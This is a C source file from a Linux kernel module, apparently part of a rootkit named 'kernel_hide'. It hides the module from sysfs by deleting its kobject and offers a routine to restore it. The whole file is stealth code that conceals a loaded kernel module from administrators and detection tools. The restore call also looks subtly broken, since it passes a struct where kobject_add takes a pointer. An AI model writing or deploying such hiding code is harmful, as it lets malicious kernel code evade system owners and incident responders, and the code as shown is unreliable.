#include "hide_module.h"

static struct kobject *saved_kobj = NULL;
static struct kset *saved_kset = NULL;
static bool sysfs_hidden = false;

int hide_module_sysfs(void)
{
    struct module *mod = this_module_ptr;
    struct module_kobject *mkobj;
    
    if (!mod || sysfs_hidden)
        return 0;
    
    mkobj = &mod->mkobj;
    if (!mkobj || !mkobj->kobj.kset)
        return -EINVAL;
    
    saved_kobj = &mkobj->kobj;
    saved_kset = mkobj->kobj.kset;
    
    kobject_del(&mkobj->kobj);
    
    sysfs_hidden = true;
    pr_info("kernel_hide: Module kobject removed from sysfs\n");
    
    return 0;
}

void restore_module_sysfs(void)
{
    struct module *mod = this_module_ptr;
    struct module_kobject *mkobj;
    int ret;
    
    if (!mod || !sysfs_hidden || !saved_kobj || !saved_kset)
        return;
    
    mkobj = &mod->mkobj;
    
    mkobj->kobj.kset = saved_kset;
    ret = kobject_add(&mkobj->kobj, saved_kset->kobj, "%s", mod->name);
    if (ret) {
        pr_err("kernel_hide: Failed to restore kobject: %d\n", ret);
        return;
    }
    
    kobject_uevent(&mkobj->kobj, KOBJ_ADD);
    
    sysfs_hidden = false;
    pr_info("kernel_hide: Module kobject restored in sysfs\n");
}